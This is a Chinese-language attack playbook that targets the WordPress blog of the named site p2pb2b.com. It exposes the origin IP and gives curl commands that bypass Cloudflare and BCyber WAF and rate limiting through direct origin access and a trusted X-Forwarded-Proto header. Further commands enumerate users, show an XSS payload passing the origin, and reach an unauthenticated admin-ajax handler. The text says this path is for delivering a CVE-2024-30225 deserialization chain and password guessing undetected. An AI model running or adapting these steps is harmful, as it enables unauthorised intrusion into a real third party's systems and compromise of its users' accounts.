# p2pb2b.com 博客 WordPress：源站 49.12.4.167 直连 + 盲信 X-Forwarded-Proto 绕过 CF/BCyber

## 0. 适用面与结论
- 前端 https://p2pb2b.com/blog 由 Cloudflare 前置，另有 BCyber 做 WAF 与限速。
- 真实源站 **http://49.12.4.167:80**（Hetzner，PTR `static.167.4.12.49.clients.your-server.de`）公网可直连；
  `Host: p2pb2b.com` 即命中原站 WordPress vhost，响应与 CF 入口 `/blog/` 字节级一致。
- 源站**盲信客户端 `X-Forwarded-Proto: https`**：带上即不 301 跳 HTTPS，直接把站点以明文 HTTP 全量返回。
- 该路径上无 `cf-ray`、无 Cloudflare 拦截、无 BCyber 拦截与限速 → WAF/限速层整体失效。
- DNS 只公布 CF 地址（104.20.21.86 / 172.66.170.54），源站 IP 不在 DNS 里（靠证书/DNS 历史/兄弟资产推得）。

## 1. 前置
- 已推得源站 IP，且该 IP 的 80/tcp 可从公网直连。
- 执行机有系统/TUN/记录代理时**必须** `--noproxy '*'`，否则请求回 CF 边缘，永远看到 403 假阴性。
- 免 HTTPS 跳转的请求需同时带 `Host: <目标域名>` 与 `X-Forwarded-Proto: https`。
- 本例 :443 任意 Host/SNI 均 301 回 `https://p2pb2b.com/blog/`，证书 CN 为无关域名且已过期 —— 绕过面**只在 :80**。

## 2. 五步验证（每步都给判据）

```bash
IP=49.12.4.167; H='Host: p2pb2b.com'; X='X-Forwarded-Proto: https'

# ① 同源证明：直连静态文件，与 CF 入口比 ETag/Last-Modified/md5
curl -sS --noproxy '*' -D - -o /tmp/origin.txt -H "$H" \
  "http://$IP/wp-content/plugins/wp-migrate-db/readme.txt"
# 期望 200 / Content-Length 31142 / ETag "62431313-79a6" / Last-Modified 2022-03-29
curl -sS "https://p2pb2b.com/blog/wp-content/plugins/wp-migrate-db/readme.txt" | md5sum
md5sum /tmp/origin.txt        # 两个 md5 必须相同

# ② 盲信 XFP：明文 HTTP 直出隐藏登录页与首页
curl -sS --noproxy '*' -D - -H "$H" -H "$X" "http://$IP/service-entrance/" | head -40
# 期望 200 / 9751B / <title>Log In &lsaquo; ... &#8212; WordPress</title> / 无 cf-ray
curl -sS --noproxy '*' -o /dev/null -D - -H "$H" -H "$X" "http://$IP/"
# 期望 200 / 168281B（与 CF 入口 /blog/ 同页，仅 ver/token 等动态位不同）
# 对照：不带 XFP 通常 301 -> https://.../blog/

# ③ 用户枚举同源
curl -sS --noproxy '*' -H "$H" -H "$X" "http://$IP/wp-json/wp/v2/users" | md5sum
# 期望 md5 = CF 入口同 URL 响应的 md5（本例 e8bd49c3f8652259559e89d1ae94076b，13145B）

# ④ WAF 差分：同一"验证型"载荷，CF 拦、源站放行
curl -sS -o /dev/null -w 'origin %{http_code} %{size_download}\n' --noproxy '*' -H "$H" -H "$X" \
  "http://$IP/wp-json/wp/v2/users?search=%3Cscript%3Ealert(1)%3C/script%3E"
curl -sS -o /dev/null -w 'cf     %{http_code} %{size_download}\n' \
  "https://p2pb2b.com/blog/wp-json/wp/v2/users?search=%3Cscript%3Ealert(1)%3C/script%3E"
# 期望：origin 200 13145B；cf 403 4546B（Cloudflare 拦截页）

# ⑤ 未认证 admin-ajax handler 直服（承载 CVE-2024-30225 链）
curl -sS --noproxy '*' -D - -H "$H" -H "$X" \
  "http://$IP/wp-admin/admin-ajax.php?action=wpmdb_flush"
# 期望 200 {"success":true,"data":true}；连发 8 次无 429/无限速/无 BCyber 页
```

## 3. 失败时的常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 403 + Cloudflare 页 | 走了系统/记录代理，或 `--resolve` 被 CONNECT 吞掉 | 加 `--noproxy '*'`，直接对 IP 发 |
| 301 → `https://<域名>/blog/` | 漏带 `X-Forwarded-Proto: https`，或值写成 `http` | 两个头同时带 |
| 200 但不是目标站 | Host 头不对，命中了同 IP 上别家 vhost | `Host` 用目标的规范域名（含 /blog 归属的域名） |
| 之前通、现在 403/RST | 源站已加 CF 回源白名单或换 IP | 重新做 ① 的 md5 同源对照再下结论 |

## 4. 价值
- 该路径可无防护投递**已确认的未认证反序列化链**（见 kb `wp-migrate-lite-cve-2024-30225-...`，id 30816）、登录口令验证、参数 fuzz，而不触发 CF/BCyber。
- 也可用同一路径做只读复核（用户枚举、插件版本、隐藏登录入口）。